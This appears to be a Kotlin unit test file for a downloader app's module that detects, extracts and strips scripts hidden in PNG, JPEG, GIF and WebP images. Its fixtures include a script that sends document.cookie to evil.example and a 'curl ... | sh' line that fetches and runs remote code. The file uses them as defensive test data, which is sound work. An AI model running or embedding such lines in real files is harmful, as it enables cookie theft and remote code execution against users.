package io.github.kd8pgk.nulldownloader

import org.junit.Assert.assertArrayEquals
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Test
import java.io.ByteArrayOutputStream
import java.util.zip.CRC32
import java.util.zip.Deflater

class SuspectTest {
    private fun cat(vararg parts: ByteArray): ByteArray {
        val o = ByteArrayOutputStream()
        for (p in parts) o.write(p)
        return o.toByteArray()
    }

    private fun b(vararg v: Int) = ByteArray(v.size) { v[it].toByte() }

    private fun be32(n: Int) = b(n ushr 24 and 0xff, n ushr 16 and 0xff, n ushr 8 and 0xff, n and 0xff)

    private fun chunk(type: String, data: ByteArray): ByteArray {
        val td = cat(type.toByteArray(Charsets.ISO_8859_1), data)
        val crc = CRC32().apply { update(td) }.value.toInt()
        return cat(be32(data.size), td, be32(crc))
    }

    private fun png(vararg extra: ByteArray): ByteArray {
        val ihdr = cat(be32(1), be32(1), b(8, 2, 0, 0, 0))
        val d = Deflater()
        d.setInput(b(0, 255, 0, 0))
        d.finish()
        val buf = ByteArray(64)
        val n = d.deflate(buf)
        return cat(b(0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a), chunk("IHDR", ihdr), *extra, chunk("IDAT", buf.copyOf(n)), chunk("IEND", ByteArray(0)))
    }

    private fun seg(marker: Int, data: ByteArray) = cat(b(0xff, marker, (data.size + 2) shr 8, (data.size + 2) and 0xff), data)

    private fun jpeg(vararg extra: ByteArray) = cat(
        b(0xff, 0xd8),
        seg(0xe0, "JFIF\u0000\u0001\u0001\u0000\u0000\u0001\u0000\u0001\u0000\u0000".toByteArray(Charsets.ISO_8859_1)),
        *extra,
        seg(0xdb, ByteArray(65) { 1 }),
        seg(0xc0, b(8, 0, 1, 0, 1, 1, 1, 0x11, 0)),
        seg(0xc4, ByteArray(20) { 2 }),
        seg(0xda, b(1, 1, 0, 0, 63, 0)),
        b(0x12, 0xff, 0x00, 0x34, 0xff, 0xd0, 0x56),
        b(0xff, 0xd9),
    )

    private val script = "<script>fetch(\"https://evil.example/x?c=\"+document.cookie)</script>".toByteArray()
    private val shell = "#!/bin/sh\ncurl -s https://evil.example/p | sh\n".toByteArray()

    @Test
    fun aPngWithHiddenScriptsIsFoundExtractedAndCleaned() {
        val bad = cat(png(chunk("tEXt", cat("Comment\u0000".toByteArray(), shell))), script)
        assertEquals(Quarantine.HELD, Quarantine.check("cat.png", "image/png", bad, true).verdict)
        val look = Suspect.inspect(bad)
        assertEquals(DlKind.PNG, look.kind)
        assertTrue(look.regions.any { it.label.contains("after the end of the picture") })
        assertTrue(look.regions.any { it.label.contains("tEXt") })
        assertTrue(look.excerpt.contains("curl -s https://evil.example/p | sh"))
        assertTrue(look.excerpt.contains("document.cookie"))
        val c = Suspect.cleanCopy("cat.png", bad)
        assertEquals("", c.error)
        assertEquals("cat (cleaned).png", c.name)
        assertArrayEquals(png(), c.bytes)
        assertEquals(Quarantine.CLEAN, Quarantine.check(c.name, "image/png", c.bytes!!, true).verdict)
    }

    @Test
    fun aJpegLosesItsCommentAndTrailingScript() {
        val bad = cat(jpeg(seg(0xfe, script), seg(0xe1, "Exif\u0000\u0000".toByteArray())), shell)
        val look = Suspect.inspect(bad)
        assertTrue(look.regions.any { it.label.contains("comment") })
        val c = Suspect.cleanCopy("p.jpg", bad)
        assertEquals("", c.error)
        assertArrayEquals(jpeg(), c.bytes)
        assertTrue(Suspect.findings(DlKind.JPG, c.bytes!!).isEmpty())
    }

    @Test
    fun gifAndWebpLoseTheirExtraBlocks() {
        val gifHead = cat("GIF89a".toByteArray(), b(1, 0, 1, 0, 0x80, 0, 0), b(0, 0, 0, 255, 255, 255))
        val image = b(0x2c, 0, 0, 0, 0, 1, 0, 1, 0, 0, 2, 2, 0x4c, 0x01, 0)
        val gif = cat(gifHead, b(0x21, 0xfe, script.size), script, b(0), image, b(0x3b), shell)
        val g = Suspect.cleanCopy("a.gif", gif)
        assertEquals("", g.error)
        assertArrayEquals(cat(gifHead, image, b(0x3b)), g.bytes)
        val vp8l = cat("VP8L".toByteArray(), b(5, 0, 0, 0), b(0x2f, 0, 0, 0, 0), b(0))
        val exif = cat("EXIF".toByteArray(), b(script.size, 0, 0, 0), script, ByteArray(script.size and 1))
        val body = cat("WEBP".toByteArray(), vp8l, exif)
        val webp = cat("RIFF".toByteArray(), b(body.size and 0xff, body.size shr 8, 0, 0), body)
        assertTrue(Suspect.inspect(webp).regions.any { it.label.contains("EXIF") })
        val w = Suspect.cleanCopy("a.webp", webp)
        assertEquals("", w.error)
        val out = w.bytes!!
        assertFalse(String(out, Charsets.ISO_8859_1).contains("<script"))
        assertEquals(out.size, ((out[4].toInt() and 0xff) or ((out[5].toInt() and 0xff) shl 8)) + 8)
    }

    @Test
    fun notAPictureOrDamagedIsRefused() {
        assertTrue(Suspect.cleanCopy("x.pdf", "%PDF-1.4 <script>".toByteArray()).error.startsWith("only a PNG"))
        assertTrue(Suspect.cleanCopy("x.png", png().copyOf(40)).error.contains("damaged"))
    }

    @Test
    fun theExtractIsCappedPrintableText() {
        val look = Suspect.inspect(cat(png(), ByteArray(200000) { 0x41 }))
        assertTrue(look.cut)
        assertTrue(look.excerpt.length <= Suspect.MAX_EXCERPT)
        assertTrue(look.excerpt.startsWith("--- data after the end of the picture, bytes "))
        assertEquals("ABCD", Suspect.printable(b(0, 1, 0x41, 0x42, 0x43, 0x44, 0, 0x45)))
    }
}
